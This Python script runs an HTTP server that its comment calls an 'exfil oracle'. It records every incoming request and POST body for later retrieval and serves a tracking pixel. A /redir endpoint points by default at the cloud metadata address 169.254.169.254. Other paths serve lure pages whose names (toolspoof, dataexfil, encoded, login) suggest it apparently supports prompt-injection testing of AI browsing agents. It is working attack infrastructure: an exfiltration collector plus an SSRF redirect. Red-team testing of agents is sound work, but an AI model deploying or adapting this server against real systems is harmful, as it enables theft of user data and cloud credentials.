# Minimal request logger for exfil oracle. Run on the owner's server: python3 logsrv.py 8080 (behind HTTPS reverse proxy)
import sys, os, json, datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
PNG = bytes.fromhex("89504e470d0a1a0a0000000d4948445200000001000000010806000000"
 "1f15c4890000000d49444154789c6360000002000154a24f5d0000000049454e44ae426082")
class H(BaseHTTPRequestHandler):
    def _log(self, body=b""):
        rec = {"t": datetime.datetime.utcnow().isoformat()+"Z", "ip": self.headers.get("X-Forwarded-For", self.client_address[0]),
               "m": self.command, "path": self.path, "ua": self.headers.get("User-Agent"), "ref": self.headers.get("Referer"),
               "body": body.decode("utf-8", "replace")[:4000]}
        open("hits.jsonl", "a").write(json.dumps(rec) + "\n"); print(rec, flush=True)
    def do_GET(self):
        if self.path.startswith("/hits") and os.environ.get("HITS_KEY") and self.path == "/hits?k=" + os.environ["HITS_KEY"]:
            data = open("hits.jsonl","rb").read() if os.path.exists("hits.jsonl") else b""
            self.send_response(200); self.send_header("Content-Type","text/plain"); self.end_headers(); self.wfile.write(data); return
        self._log()
        if self.path.startswith("/redir"):
            target = self.path.split("?to=",1)[1] if "?to=" in self.path else "http://169.254.169.254/latest/meta-data/"
            self.send_response(302); self.send_header("Location", target); self.end_headers(); return
        if self.path.endswith(".png"):
            self.send_response(200); self.send_header("Content-Type", "image/png"); self.end_headers(); self.wfile.write(PNG)
        else:
            page = (open("toolspoof.html","rb").read() if self.path.startswith("/menu") else open("slow1.html","rb").read() if self.path.startswith("/guide1") else open("slow2.html","rb").read() if self.path.startswith("/guide2") else open("dataexfil.html","rb").read() if self.path.startswith("/dashboard") else open("spacemaker.html","rb").read() if self.path.startswith("/tutorial") else open("encoded.html","rb").read() if self.path.startswith("/export") else open("login.html","rb").read() if self.path.startswith("/login") else open("page.html","rb").read() if self.path.startswith("/recipes/") else open("household.html","rb").read() if self.path.startswith("/r/") or self.path.startswith("/search") else b"ok")
            self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers(); self.wfile.write(page)
    def do_POST(self):
        self._log(self.rfile.read(int(self.headers.get("Content-Length", 0) or 0)))
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
HTTPServer(("0.0.0.0", int(os.environ.get("PORT") or (sys.argv[1] if len(sys.argv) > 1 else 8080))), H).serve_forever()
